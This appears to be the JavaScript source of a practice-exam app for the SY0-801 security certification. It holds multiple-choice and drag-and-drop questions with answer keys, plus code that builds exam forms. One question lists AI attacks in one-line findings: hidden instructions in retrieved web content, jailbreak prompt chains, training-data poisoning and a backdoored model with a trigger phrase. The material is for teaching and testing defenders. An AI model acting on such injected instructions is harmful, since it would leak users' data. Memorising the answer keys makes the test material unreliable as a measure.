called?","options":[{"id":"A","text":"Canary account","correct":true},{"id":"B","text":"Honeynet","correct":false},{"id":"C","text":"Honeyfile","correct":false},{"id":"D","text":"Privileged access workstation","correct":false}],"explanation":"A canary account is a deception control that exists only to be attacked. Honeynets are networks, honeyfiles are decoy documents, and a PAW is a hardened administrative endpoint.","reference":"SY0-801 objective 4.1 - Given a scenario, apply mitigating controls, techniques and solutions to secure the environment","tag":"new"},{"id":"e040","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.1","stem":"Marketing wants its brand logo displayed beside outgoing mail in participating mailboxes. Which combination is required?","options":[{"id":"A","text":"BIMI with an enforced DMARC policy","correct":true},{"id":"B","text":"SPF alone","correct":false},{"id":"C","text":"DKIM with a 1024-bit key","correct":false},{"id":"D","text":"A TLS certificate on the mail gateway","correct":false}],"explanation":"Brand Indicators for Message Identification requires an enforced DMARC policy plus a published brand logo record. SPF and DKIM authenticate the message but do not drive logo display.","reference":"SY0-801 objective 4.1 - Given a scenario, apply mitigating controls, techniques and solutions to secure the environment","tag":"new"},{"id":"e041","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.1","stem":"A rogue access point appears in the office, broadcasting the corporate SSID to capture credentials. Which control detects and blocks it?","options":[{"id":"A","text":"Wireless intrusion prevention system (WIPS)","correct":true},{"id":"B","text":"Host-based intrusion prevention system (HIPS)","correct":false},{"id":"C","text":"Network-based intrusion detection system (NIDS) in promiscuous mode","correct":false},{"id":"D","text":"A content filter","correct":false}],"explanation":"A WIPS monitors the radio spectrum for rogue access points and deauthenticates or blocks them. NIDS sees wired traffic only, and HIPS runs on endpoints.","reference":"SY0-801 objective 4.1 - Given a scenario, apply mitigating controls, techniques and solutions to secure the environment"},{"id":"e042","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.2","stem":"Which phase of the asset management life cycle includes sanitising media before it leaves the organisation?","options":[{"id":"A","text":"Acquisition/procurement","correct":false},{"id":"B","text":"Assignment/accounting","correct":false},{"id":"C","text":"Monitoring/asset tracking","correct":false},{"id":"D","text":"Disposal/decommissioning","correct":true}],"explanation":"Disposal/decommissioning is where sanitisation and destruction happen. Objective 4.2 defines the life cycle as planning, acquisition, assignment, monitoring, and disposal.","reference":"SY0-801 objective 4.2 - Explain the security implications of proper hardware, software and data asset management"},{"id":"e043","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.3","stem":"Cloud workloads keep drifting away from the approved baseline - public buckets appear, encryption is disabled, logging is turned off. Which tool is designed to identify this?","options":[{"id":"A","text":"Cloud security posture management (CSPM)","correct":true},{"id":"B","text":"IP address management (IPAM)","correct":false},{"id":"C","text":"Security information and event management (SIEM)","correct":false},{"id":"D","text":"A packet analyzer","correct":false}],"explanation":"CSPM continuously compares cloud configuration against policy and flags drift and misconfiguration. IPAM manages address space, SIEM correlates events, and a packet analyzer inspects traffic.","reference":"SY0-801 objective 4.3 - Given a scenario, perform tasks associated with vulnerability management","tag":"new"},{"id":"e044","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.3","stem":"After a merger two sites both use 10.0.0.0/24, and site-to-site tunnels now conflict. Which practice resolves this systematically?","options":[{"id":"A","text":"IP address management (IPAM)","correct":true},{"id":"B","text":"NetFlow sampling","correct":false},{"id":"C","text":"Port mirroring","correct":false},{"id":"D","text":"802.1X","correct":false}],"explanation":"IPAM inventories subnets and allocations so overlaps are found before deployment. Objective 4.3 lists IPAM as a vulnerability-management identification method for exactly this reason.","reference":"SY0-801 objective 4.3 - Given a scenario, perform tasks associated with vulnerability management","tag":"new"},{"id":"e045","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.4","stem":"Analysts need a summary of traffic volumes and top talkers between subnets, but capturing full packets is too expensive. Which data source fits?","options":[{"id":"A","text":"NetFlow/IPFIX records","correct":true},{"id":"B","text":"Full packet capture","correct":false},{"id":"C","text":"System images","correct":false},{"id":"D","text":"Memory dumps","correct":false}],"explanation":"Flow records describe who talked to whom, how much and when, without payload. Objective 4.4 lists NetFlow and SNMP as monitoring protocols, while 4.8 lists NetFlow/IPFIX as an investigation data source.","reference":"SY0-801 objective 4.4 - Explain security alerting and monitoring concepts and tools"},{"id":"e046","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.4","stem":"A SIEM generates so many alerts that analysts ignore it; roughly 80% are benign duplicate detections. What is the MOST appropriate first action?","options":[{"id":"A","text":"Tune the alert thresholds and correlation rules","correct":true},{"id":"B","text":"Disable the highest-volume detections","correct":false},{"id":"C","text":"Hire more analysts","correct":false},{"id":"D","text":"Replace the SIEM with a packet analyzer","correct":false}],"explanation":"Alert tuning is an explicit 4.4 activity. Suppressing detections without analysis creates blind spots, and staffing or tool replacement does not address noisy logic.","reference":"SY0-801 objective 4.4 - Explain security alerting and monitoring concepts and tools"},{"id":"e047","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.5","stem":"Which authentication method is phishing-resistant and does not rely on a shared secret being sent to the server?","options":[{"id":"A","text":"Passkey (FIDO2 credential)","correct":true},{"id":"B","text":"SMS one-time password","correct":false},{"id":"C","text":"Password plus security question","correct":false},{"id":"D","text":"TOTP soft token","correct":false}],"explanation":"Passkeys are bound to the relying party's origin and use public-key cryptography, so a lookalike site cannot replay them. OTPs, including TOTP and SMS, can be relayed by a real-time phishing proxy.","reference":"SY0-801 objective 4.5 - Given a scenario, apply concepts related to identity and access management","tag":"new"},{"id":"e048","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.5","stem":"An engineer needs administrator rights for a single 30-minute task and nothing more. Which access model fits BEST?","options":[{"id":"A","text":"Just-in-time access","correct":true},{"id":"B","text":"Role-based access control with a standing admin role","correct":false},{"id":"C","text":"Mandatory access control","correct":false},{"id":"D","text":"Discretionary access control","correct":false}],"explanation":"Just-in-time access grants elevated rights for a bounded period after approval, then removes them. A standing admin role creates exactly the standing privilege that JIT is designed to eliminate.","reference":"SY0-801 objective 4.5 - Given a scenario, apply concepts related to identity and access management"},{"id":"e049","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.5","stem":"Which set of properties is MOST important for an emergency access ('break-glass') account?","options":[{"id":"A","text":"Documented ownership, vaulted credentials, monitored use and periodic testing","correct":true},{"id":"B","text":"Shared by the whole team and excluded from logging to avoid noise","correct":false},{"id":"C","text":"Granted permanent domain administrator rights with a non-expiring password","correct":false},{"id":"D","text":"Stored in the ticketing system as a plain-text note","correct":false}],"explanation":"Emergency access accounts must work when normal identity systems fail, so they are vaulted, tightly owned, excluded from ordinary workflows, and heavily monitored. Every use should generate an alert and a review.","reference":"SY0-801 objective 4.5 - Given a scenario, apply concepts related to identity and access management"},{"id":"e050","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.6","stem":"An agentic AI assistant is given permission to disable user accounts when it detects suspicious behaviour. Which control is MOST important before enabling it?","options":[{"id":"A","text":"Guardrails that bound its actions with human approval for destructive operations","correct":true},{"id":"B","text":"A larger context window so it can see more logs","correct":false},{"id":"C","text":"A more capable model so it makes fewer mistakes","correct":false},{"id":"D","text":"Removing logging to reduce cost","correct":false}],"explanation":"Objective 4.6 lists guardrails and automation logic as core considerations for automation, and explicitly names agentic AI. An agent with write access needs hard limits and human approval for irreversible actions, not a better model.","reference":"SY0-801 objective 4.6 - Given a scenario, apply automation and orchestration solutions to secure operations","tag":"new"},{"id":"e051","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.6","stem":"Terraform templates define the approved state of infrastructure, and a scheduled job re-applies them whenever drift is detected. Which automation use case is this?","options":[{"id":"A","text":"Desired state management","correct":true},{"id":"B","text":"Ticket management","correct":false},{"id":"C","text":"Anomaly detection","correct":false},{"id":"D","text":"User provisioning","correct":false}],"explanation":"Desired state management continuously reconciles actual configuration to a declared baseline. It is listed under automation use cases in objective 4.6.","reference":"SY0-801 objective 4.6 - Given a scenario, apply automation and orchestration solutions to secure operations"},{"id":"e052","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.7","stem":"During a ransomware incident, which activity belongs to the NEGOTIATION step?","options":[{"id":"A","text":"Engaging the actor through an approved channel, with legal, to buy recovery time and verify any decryptor","correct":true},{"id":"B","text":"Restoring systems from verified backups","correct":false},{"id":"C","text":"Sending breach notifications to affected customers","correct":false},{"id":"D","text":"Removing the malware from infected hosts","correct":false}],"explanation":"SY0-801 places negotiation inside containment, between isolation and eradication. It covers controlled engagement and verification of recovery claims; the payment decision is an executive and legal call, and notification is a separate, later step.","reference":"SY0-801 objective 4.7 - Summarize concepts associated with incident response activities","tag":"new"},{"id":"e053","type":"mcq-multi","exam":"801","domain":"4.0","obj":"4.7","stem":"In a confirmed breach of customer personal data, which TWO are external notification recipients named in objective 4.7?","options":[{"id":"A","text":"Affected customers","correct":true},{"id":"B","text":"Law enforcement","correct":true},{"id":"C","text":"The internal help desk","correct":false},{"id":"D","text":"The security operations centre","correct":false},{"id":"E","text":"The vendor's marketing team","correct":false}],"explanation":"Objective 4.7 separates notification/external reporting into stakeholders, customers, law enforcement and mandatory reporting. The help desk and SOC are internal, and marketing is not a notification recipient.","reference":"SY0-801 objective 4.7 - Summarize concepts associated with incident response activities","selectCount":2},{"id":"e054","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.7","stem":"Which post-incident artifact records root cause and the corrective actions agreed after an incident?","options":[{"id":"A","text":"Post-incident report (PIR)","correct":true},{"id":"B","text":"Backout plan","correct":false},{"id":"C","text":"Rules of engagement","correct":false},{"id":"D","text":"Statement of work","correct":false}],"explanation":"The PIR captures root cause analysis, lessons learned and assigned follow-up actions. It closes the post-incident phase in objective 4.7.","reference":"SY0-801 objective 4.7 - Summarize concepts associated with incident response activities","tag":"new"},{"id":"e055","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.8","stem":"Why is a memory dump captured before a disk image during an investigation?","options":[{"id":"A","text":"Memory contents are more volatile and are lost on shutdown or reboot","correct":true},{"id":"B","text":"Memory dumps are smaller and therefore more reliable","correct":false},{"id":"C","text":"Disk images require a warrant but memory does not","correct":false},{"id":"D","text":"Disk images cannot be hashed for integrity","correct":false}],"explanation":"Volatile data - RAM, running processes, network connections and session keys - disappears when the host loses power. Objective 4.8 lists memory dumps, system images and bit-level copies as distinct sources, and preservation drives the order.","reference":"SY0-801 objective 4.8 - Given a scenario, use data, artifacts and sources to support a security investigation"},{"id":"e056","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.8","stem":"What does IPFIX provide to an investigation?","options":[{"id":"A","text":"Flow records describing sessions between hosts","correct":true},{"id":"B","text":"Full packet payloads","correct":false},{"id":"C","text":"A bit-level copy of a disk","correct":false},{"id":"D","text":"The contents of physical memory","correct":false}],"explanation":"IPFIX is the standardised flow-export format, alongside NetFlow. It answers who, when and how much, but not what was said - payload requires packet capture.","reference":"SY0-801 objective 4.8 - Given a scenario, use data, artifacts and sources to support a security investigation"},{"id":"e057","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.1","stem":"A document states that all workforce passwords must be at least 14 characters and must not be reused across systems. Which GRC artifact is this?","options":[{"id":"A","text":"Policy","correct":false},{"id":"B","text":"Standard","correct":true},{"id":"C","text":"Procedure","correct":false},{"id":"D","text":"Guideline","correct":false}],"explanation":"A standard specifies mandatory, measurable requirements such as length and reuse rules. The policy states the intent, the procedure describes how to comply, and a guideline is advisory.","reference":"SY0-801 objective 5.1 - Explain the importance of governance, risk and compliance artifacts"},{"id":"e058","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.1","stem":"Which artifact gives step-by-step response instructions for one specific alert, including commands and escalation contacts?","options":[{"id":"A","text":"Runbook","correct":true},{"id":"B","text":"Acceptable use policy","correct":false},{"id":"C","text":"Business continuity plan","correct":false},{"id":"D","text":"Reference architecture","correct":false}],"explanation":"A runbook is task-specific operational guidance. An AUP governs acceptable behaviour, a BCP covers continuity of the business, and a reference architecture is a design template.","reference":"SY0-801 objective 5.1 - Explain the importance of governance, risk and compliance artifacts"},{"id":"e059","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.2","stem":"An asset is worth $80,000 and a flood would destroy 25% of it. The flood is expected once every four years. What is the annualised loss expectancy (ALE)?","options":[{"id":"A","text":"$5,000","correct":true},{"id":"B","text":"$20,000","correct":false},{"id":"C","text":"$80,000","correct":false},{"id":"D","text":"$320,000","correct":false}],"explanation":"SLE = $80,000 x 0.25 = $20,000. ARO = 1/4 = 0.25. ALE = SLE x ARO = $5,000. Objective 5.2 lists SLE, ARO and ALE as the quantitative risk terms.","reference":"SY0-801 objective 5.2 - Explain the impact of risk management processes on the security of the organization"},{"id":"e060","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.3","stem":"Migrating an application away from a vendor would cost more than the contract is worth and would take two years. Which third-party risk is this?","options":[{"id":"A","text":"Vendor lock-in","correct":true},{"id":"B","text":"Conflict of interest","correct":false},{"id":"C","text":"Residual risk","correct":false},{"id":"D","text":"Due diligence","correct":false}],"explanation":"Vendor lock-in is the practical or financial inability to leave a provider. Objective 5.3 lists it alongside ROI, geography, staffing and legal constraints as a limitation to assess before signing.","reference":"SY0-801 objective 5.3 - Explain the assessment and management processes associated with third-party risk"},{"id":"e061","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.4","stem":"A hospital is the controller of patient data and uses a SaaS vendor as processor. A patient exercises the right to be forgotten. Who must action the request?","options":[{"id":"A","text":"The hospital, which instructs the processor to delete the data","correct":true},{"id":"B","text":"The patient must contact the SaaS vendor directly","correct":false},{"id":"C","text":"The SaaS vendor, because it stores the data","correct":false},{"id":"D","text":"Nobody, because controller obligations do not survive outsourcing","correct":false}],"explanation":"The controller determines purpose and means, so the controller owns the request and directs the processor. Objective 5.4 lists controller vs processor, right to be forgotten and processing restrictions together for this reason.","reference":"SY0-801 objective 5.4 - Summarize elements of effective security compliance"},{"id":"e062","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.5","stem":"Which model attributes an intrusion to four connected elements - adversary, capability, infrastructure and victim?","options":[{"id":"A","text":"Diamond Model of Intrusion Analysis","correct":true},{"id":"B","text":"MITRE ATT&CK","correct":false},{"id":"C","text":"Cyber Kill Chain","correct":false},{"id":"D","text":"NIST CSF","correct":false}],"explanation":"The Diamond Model arranges adversary, capability, infrastructure and victim at four points. ATT&CK catalogues adversary tactics and techniques, and the Kill Chain describes sequential phases of an attack.","reference":"SY0-801 objective 5.5 - Explain concepts associated with audit and assessment activities","tag":"new"},{"id":"e063","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.5","stem":"A tester is given valid credentials and network access but no source code and only partial knowledge of internal design. Which testing environment is this?","options":[{"id":"A","text":"Known environment","correct":false},{"id":"B","text":"Unknown environment","correct":false},{"id":"C","text":"Partially known environment","correct":true},{"id":"D","text":"Physical testing","correct":false}],"explanation":"Partially known (grey-box) testing supplies some inside knowledge without full disclosure. Known is full disclosure (white-box); unknown simulates an external attacker (black-box).","reference":"SY0-801 objective 5.5 - Explain concepts associated with audit and assessment activities"},{"id":"e064","type":"mcq-single","exam":"801","domain":"5.0","obj":"5.6","stem":"An employee fails a third consecutive phishing simulation. Which training type is MOST appropriate?","options":[{"id":"A","text":"Corrective training","correct":true},{"id":"B","text":"Initial/onboarding training","correct":false},{"id":"C","text":"Ongoing awareness campaign","correct":false},{"id":"D","text":"Executive briefing","correct":false}],"explanation":"Corrective training targets a specific demonstrated weakness after a failure. Initial training is for new starters, and ongoing awareness is the general campaign for everyone.","reference":"SY0-801 objective 5.6 - Given a scenario, apply security awareness concepts to improve organizational security"}];
const SY801_PBQS=[
 {
  "id": "sy801-p1",
  "type": "pbq-placement",
  "exam": "801",
  "domain": "2.0",
  "obj": "2.6",
  "title": "AI Threat Classification",
  "scenario": "A security review of the organisation's AI features produced the findings below. Classify each finding by the AI threat it represents. Two findings are not AI-specific threats - place them in the Not an AI risk zone.",
  "items": [
   {
    "id": "ai1",
    "label": "Retrieved web content hides instructions that make the assistant forward chat history",
    "icon": "file",
    "correct": "prompt"
   },
   {
    "id": "ai2",
    "label": "A user chains crafted prompts to bypass the model's safety guardrails",
    "icon": "grid",
    "correct": "prompt"
   },
   {
    "id": "ai3",
    "label": "Contributors seed biased documents into the corpus used to fine-tune the model",
    "icon": "file",
    "correct": "poison"
   },
   {
    "id": "ai4",
    "label": "An attacker publishes a fine-tuned model with a hidden trigger phrase",
    "icon": "target",
    "correct": "model"
   },
   {
    "id": "ai5",
    "label": "Crafted inputs are tuned until the fraud classifier stops flagging them",
    "icon": "alert",
    "correct": "model"
   },
   {
    "id": "ai6",
    "label": "The assistant invents a refund policy that does not exist and a customer relies on it",
    "icon": "file",
    "correct": "output"
   },
   {
    "id": "ai7",
    "label": "The hiring model systematically downgrades candidates from one region",
    "icon": "grid",
    "correct": "output"
   },
   {
    "id": "ai8",
    "label": "A regulator asks why a loan was denied and nobody can explain the model's reasoning",
    "icon": "check",
    "correct": "output"
   },
   {
    "id": "ai9",
    "label": "A prompt causes the assistant to reveal another tenant's conversation history",
    "icon": "lock",
    "correct": "privacy"
   },
   {
    "id": "ai10",
    "label": "A stolen session token is replayed against the internal AI console",
    "icon": "key",
    "correct": "privacy"
   },
   {
    "id": "ai11",
    "label": "A prompt makes the assistant's code tool run shell commands on its host",
    "icon": "terminal",
    "correct": "privacy"
   },
   {
    "id": "ai12",
    "label": "A volumetric DDoS saturates the public marketing website",
    "icon": "cloud",
    "correct": "na"
   },
   {
    "id": "ai13",
    "label": "A visitor follows an employee through the badge-controlled lobby door",
    "icon": "home",
    "correct": "na"
   }
  ],
  "zones": [
   {
    "id": "prompt",
    "label": "Prompt injection / jailbreaking",
    "desc": "Instructions or guardrail bypass in the input"
   },
   {
    "id": "poison",
    "label": "Data poisoning",
    "desc": "Tampering with training or retrieval data"
   },
   {
    "id": "model",
    "label": "Model manipulation / evasion",
    "desc": "Tampering with the model or dodging its decisions"
   },
   {
    "id": "output",
    "label": "Output quality",
    "desc": "Bias, hallucination, explainability"
   },
   {
    "id": "privacy",
    "label": "Privacy, session and code execution",
    "desc": "Data loss, hijacked session, code execution"
   },
   {
    "id": "na",
    "label": "Not an AI risk",
    "desc": "Not specific to AI usage"
   }
  ],
  "explanation": "Objective 2.6 separates threats that act on the prompt (injection, jailbreaking), on the training or retrieval data (poisoning), on the model itself (manipulation, evasion), on the quality of the output (bias, hallucination, explainability), and on exposure or execution (data loss, privacy, session hijacking, code execution). A DDoS and a tailgating attempt are real threats but they are not AI-specific risks.",
  "reference": "SY0-801 objective 2.6 - AI threats and vulnerabilities"
 },
 {
  "id": "sy801-p2",
  "type": "pbq-sequence",
  "exam": "801",
  "domain": "4.0",
  "obj": "4.7",
  "title": "Incident Response with Negotiation",
  "scenario": "A ransomware incident has been confirmed on 40 endpoints and two file servers. Order the response activities according to the SY0-801 incident response process. One action is not a valid step in the process - place it in the Invalid Step zone.",
  "items": [
   {
    "id": "ir0",
    "label": "Preparation: maintain playbooks, run tabletop exercises and confirm roles before an incident",
    "correctPosition": 0
   },
   {
    "id": "ir1",
    "label": "Identification: detection, internal and external advisories, and threat hunting to scope the event",
    "correctPosition": 1
   },
   {
    "id": "ir2",
    "label": "Investigation: digital forensics with chain of custody, preservation and e-discovery",
    "correctPosition": 2
   },
   {
    "id": "ir3",
    "label": "Containment: quarantine and isolate affected hosts and accounts",
    "correctPosition": 3
   },
   {
    "id": "ir4",
    "label": "Negotiation: engage the actor through an approved channel with legal to buy time and verify any decryptor",
    "correctPosition": 4
   },
   {
    "id": "ir5",
    "label": "Eradication and recovery: remove the malware and restore from verified, immutable backups",
    "correctPosition": 5
   },
   {
    "id": "ir6",
    "label": "Notification and external reporting: stakeholders, customers, law enforcement and any mandatory reporting",
    "correctPosition": 6
   },
   {
    "id": "ir7",
    "label": "Post-incident: lessons learned, root cause analysis and a post-incident report",
    "correctPosition": 7
   },
   {
    "id": "ir-invalid",
    "label": "Pay the ransom immediately and delay all notification until systems are restored",
    "correctPosition": -1,
    "invalid": true
   }
  ],
  "explanation": "SY0-801 keeps preparation, identification, investigation, containment, eradication/recovery, notification/reporting and post-incident activity, and places negotiation inside containment. Payment is not a process step; it is an executive and legal decision that is never made before containment or in place of notification obligations.",
  "reference": "SY0-801 objective 4.7 - Incident response"
 },
 {
  "id": "sy801-p3",
  "type": "pbq-compliance",
  "exam": "801",
  "domain": "2.0",
  "obj": "2.3",
  "title": "Threat Vector Identification",
  "scenario": "A threat-intelligence review mapped recent intrusions against the organisation. Match each scenario to the threat vector it represents.",
  "pairs": [
   {
    "id": "v1",
    "scenario": "A contractor receives a rich-media message on their phone linking to a fake payroll portal.",
    "correct": "Message-based (SMS/RCS)"
   },
   {
    "id": "v2",
    "scenario": "A sticker placed over a restaurant table's QR code sends diners to a card-harvesting page.",
    "correct": "Image-based (QR code)"
   },
   {
    "id": "v3",
    "scenario": "An extension reads the authentication cookie after login and replays it from another country.",
    "correct": "Browser-based (session token)"
   },
   {
    "id": "v4",
    "scenario": "certutil is used to download and run a payload, and no new binary is written to disk.",
    "correct": "Built-in tools (living off the land)"
   },
   {
    "id": "v5",
    "scenario": "A managed service provider's update channel pushes a backdoored agent to every customer.",
    "correct": "Supply chain (third party/MSP)"
   },
   {
    "id": "v6",
    "scenario": "A video call from a synthetic 'CFO' authorises an urgent wire transfer.",
    "correct": "Human-based (deepfake impersonation)"
   },
   {
    "id": "v7",
    "scenario": "A USB drive labelled 'HR salaries' is dropped in the lobby and plugged into a workstation.",
    "correct": "External media (malicious USB)"
   },
   {
    "id": "v8",
    "scenario": "An attacker sniffs keystrokes from a wireless keyboard over Bluetooth.",
    "correct": "Signal-based (Bluetooth/NFC)"
   },
   {
    "id": "v9",
    "scenario": "An intruder follows an employee through the badge-controlled lobby door.",
    "correct": "Physical (tailgating)"
   },
   {
    "id": "v10",
    "scenario": "A marketing email arrives without the corporate logo in the recipient's inbox.",
    "correct": "Not a threat vector"
   }
  ],
  "frameworks": [
   "Message-based (SMS/RCS)",
   "Image-based (QR code)",
   "Browser-based (session token)",
   "Built-in tools (living off the land)",
   "Supply chain (third party/MSP)",
   "Human-based (deepfake impersonation)",
   "External media (malicious USB)",
   "Signal-based (Bluetooth/NFC)",
   "Physical (tailgating)",
   "Not a threat vector"
  ],
  "explanation": "Objective 2.3 groups vectors by delivery path: message (email, SMS, RCS, IM, collaboration), image (QR codes, embedded content), attachment (macros, RTF, PDF), browser (extensions, JavaScript, cookies, session tokens, password managers), network, remote access, endpoint, built-in tools, supply chain, external media, human, IoT, OT, physical and signal. Missing BIMI branding is a mail-authentication and branding gap, not a vector.",
  "reference": "SY0-801 objective 2.3 - Threat vectors and sources"
 },
 {
  "id": "sy801-p4",
  "type": "pbq-placement",
  "exam": "801",
  "domain": "1.0",
  "obj": "1.1",
  "title": "Control Type Classification",
  "scenario": "A controls inventory is being classified for a risk assessment. Place each control under the control type it primarily represents.",
  "items": [
   {
    "id": "c1",
    "label": "Web application firewall blocks a SQL injection attempt",
    "icon": "shield",
    "correct": "preventive"
   },
   {
    "id": "c2",
    "label": "EDR blocks execution of a known malicious binary",
    "icon": "shield",
    "correct": "preventive"
   },
   {
    "id": "c3",
    "label": "SIEM correlates failed logins and raises an alert",
    "icon": "alert",
    "correct": "detective"
   },
   {
    "id": "c4",
    "label": "File integrity monitoring reports a changed system binary",
    "icon": "file",
    "correct": "detective"
   },
   {
    "id": "c5",
    "label": "Team restores a server from last night's verified backup",
    "icon": "refresh",
    "correct": "corrective"
   },
   {
    "id": "c6",
    "label": "Patch is applied to remove the exploited flaw after an incident",
    "icon": "check",
    "correct": "corrective"
   },
   {
    "id": "c7",
    "label": "Warning signage and lighting discourage anyone from attempting entry",
    "icon": "home",
    "correct": "deterring"
   },
   {
    "id": "c8",
    "label": "Inline IPS protects a legacy device that cannot be patched",
    "icon": "lock",
    "correct": "compensating"
   },
   {
    "id": "c9",
    "label": "Acceptable use policy states which software may be installed",
    "icon": "file",
    "correct": "directive"
   },
   {
    "id": "c10",
    "label": "Security awareness training tells staff how to report phishing",
    "icon": "study",
    "correct": "directive"
   },
   {
    "id": "c11",
    "label": "Badge reader restricts entry to the server room",
    "icon": "lock",
    "correct": "preventive"
   },
   {
    "id": "c12",
    "label": "Honeytoken file alerts when it is opened",
    "icon": "target",
    "correct": "detective"
   }
  ],
  "zones": [
   {
    "id": "preventive",
    "label": "Preventive",
    "desc": "Stops the event"
   },
   {
    "id": "detective",
    "label": "Detective",
    "desc": "Discovers or alerts on the event"
   },
   {
    "id": "corrective",
    "label": "Corrective",
    "desc": "Restores after the event"
   },
   {
    "id": "deterring",
    "label": "Deterring",
    "desc": "Discourages the attempt"
   },
   {
    "id": "compensating",
    "label": "Compensating",
    "desc": "Substitutes for an unavailable control"
   },
   {
    "id": "directive",
    "label": "Directive",
    "desc": "Directs behaviour through rules"
   }
  ],
  "explanation": "Objective 1.1 lists preventive, deterring, corrective, detective, compensating and directive as the control types, and separates them from the categories (technical/logical, managerial/administrative, physical/environmental, operational). Blocking controls are preventive, alerting controls are detective, recovery actions are corrective, discouragement is deterring, substitution for an impossible control is compensating, and rules that direct behaviour are directive.",
  "reference": "SY0-801 objective 1.1 - Security concepts and controls"
 }
];
const SY801_META={code:'SY0-801',version:'V8',objectives:'2.0',launch:'17 November 2026',built:'November 2026',source:'comptia.org/en-us/certifications/security/v8/'};


// ============================================================
// UTILITIES
// ============================================================
const $ = id => document.getElementById(id);
const esc = s => String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
// Escapes first, then applies the two safe inline formats used by the bank:
// **bold** markers and newlines.
const fmt = s => esc(s).replace(/\*\*([^*]+)\*\*/g,'<strong>$1</strong>').replace(/\n/g,'<br>');
function shuffle(arr) { const a=[...arr]; for(let i=a.length-1;i>0;i--){const j=Math.floor(Math.random()*(i+1));[a[i],a[j]]=[a[j],a[i]];} return a; }
function uuid() { return crypto.randomUUID ? crypto.randomUUID() : Math.random().toString(36).slice(2)+Date.now().toString(36); }
function showScreen(id) {
  document.querySelectorAll('.screen').forEach(s=>s.classList.remove('active'));
  $(id).classList.add('active');
  document.body.dataset.nav=(id==='exam-screen'||id==='results-screen')?'hidden':'visible';
}
function openModal(id) { $(id).classList.add('open'); }
function closeModal(id) { $(id).classList.remove('open'); }

// ============================================================
// EXAM SETUP
// ============================================================
function mulberry32(a){return function(){a|=0;a=a+0x6D2B79F5|0;let t=Math.imul(a^a>>>15,1|a);t=t+Math.imul(t^t>>>7,61|t)^t;return((t^t>>>14)>>>0)/4294967296;};}
function seededShuffle(arr,seed){
  const r=mulberry32(seed>>>0),out=[...arr];
  for(let i=out.length-1;i>0;i--){const j=Math.floor(r()*(i+1));[out[i],out[j]]=[out[j],out[i]];}
  return out;
}
const EXAM_PBQ_DISTRIBUTION=[5,4,6,5,4]; // 24 PBQs across five forms, zero overlap
const EXAM_VARIANTS=[
  {id:1,name:'Exam A',label:'Full Exam A',seed:0x51C0DE01},
  {id:2,name:'Exam B',label:'Full Exam B',seed:0x51C0DE02},
  {id:3,name:'Exam C',label:'Full Exam C',seed:0x51C0DE03},
  {id:4,name:'Exam D',label:'Full Exam D',seed:0x51C0DE04},
  {id:5,name:'Exam E',label:'Full Exam E',seed:0x51C0DE05},
];

// Distribute the PBQ pool across exam forms. Every form gets a disjoint slice,
// preferring a different PBQ type for each slot so no form repeats a family
// unless the pool forces it.
function partitionPBQsByForm(pool, forms){
  const out=[]; const used=new Set();
  const ordered=seededShuffle(pool, 0x5EEDBEEF);
  for(let f=0; f<forms; f++){
    const need=EXAM_PBQ_DISTRIBUTION[f]||0;
    const picked=[], types=new Set();
    for(const q of ordered){
      if(picked.length>=need) break;
      if(used.has(q.id)||types.has(q.type)) continue;
      picked.push(q); types.add(q.type); used.add(q.id);
    }
    for(const q of ordered){
      if(picked.length>=need) break;
      if(used.has(q.id)) continue;
      picked.push(q); used.add(q.id);
    }
    out.push(picked);
  }
  return out;
}

// Full-form MCQ allocation. Each form gets SY0-701 domain weights; items are
// dealt from one seeded deck per domain so forms share nothing unless a domain's
// pool is smaller than the five forms need, in which case the deck wraps and the
// repeats are spread as evenly as possible.
let _MCQ_FORM_CACHE=null;
function _formTargets(need){
  const ds=Object.keys(DOMAIN_WEIGHTS),t={};let sum=0;
  ds.forEach(d=>{t[d]=Math.floor(need*DOMAIN_WEIGHTS[d]/100);sum+=t[d];});
  const rem=ds.map(d=>[d,need*DOMAIN_WEIGHTS[d]/100-t[d]]).sort((a,b)=>b[1]-a[1]);
  for(let i=0;sum<need;i++,sum++)t[rem[i%rem.length][0]]++;
  return t;
}
function mcqForms(){
  if(_MCQ_FORM_CACHE)return _MCQ_FORM_CACHE;
  const forms=EXAM_VARIANTS.map(()=>[]);
  const targets=EXAM_VARIANTS.map((v,f)=>_formTargets(90-((pbqForms()[f]||[]).length)));
  Object.keys(DOMAIN_WEIGHTS).forEach((d,i)=>{
    const deck=seededShuffle(SEED_QUESTIONS.filter(q=>q.domain===d),0x51F0A000+i);
    const taken=forms.map(()=>new Set());let cur=0,left=true;
    // Deal one item per form per round, so any wrap-around repeats spread across forms.
    while(left){
      left=false;
      for(let f=0;f<forms.length;f++){
        if(taken[f].size>=targets[f][d])continue;
        left=true;
        let guard=0,q=deck[cur%deck.length];
        while(taken[f].has(q.id)&&guard++<deck.length){cur++;q=deck[cur%deck.length];}
        cur++;taken[f].add(q.id);forms[f].push(q);
      }
    }
  });
  EXAM_VARIANTS.forEach((v,f)=>{forms[f]=seededShuffle(forms[f],v.seed);});
  _MCQ_FORM_CACHE=forms;
  return forms;
}
let _PBQ_FORM_CACHE=null;
function pbqForms(){
  if(!_PBQ_FORM_CACHE) _PBQ_FORM_CACHE=partitionPBQsByForm(PBQ_EXAM_POOL, EXAM_VARIANTS.length);
  return _PBQ_FORM_CACHE;
}


// ============================================================
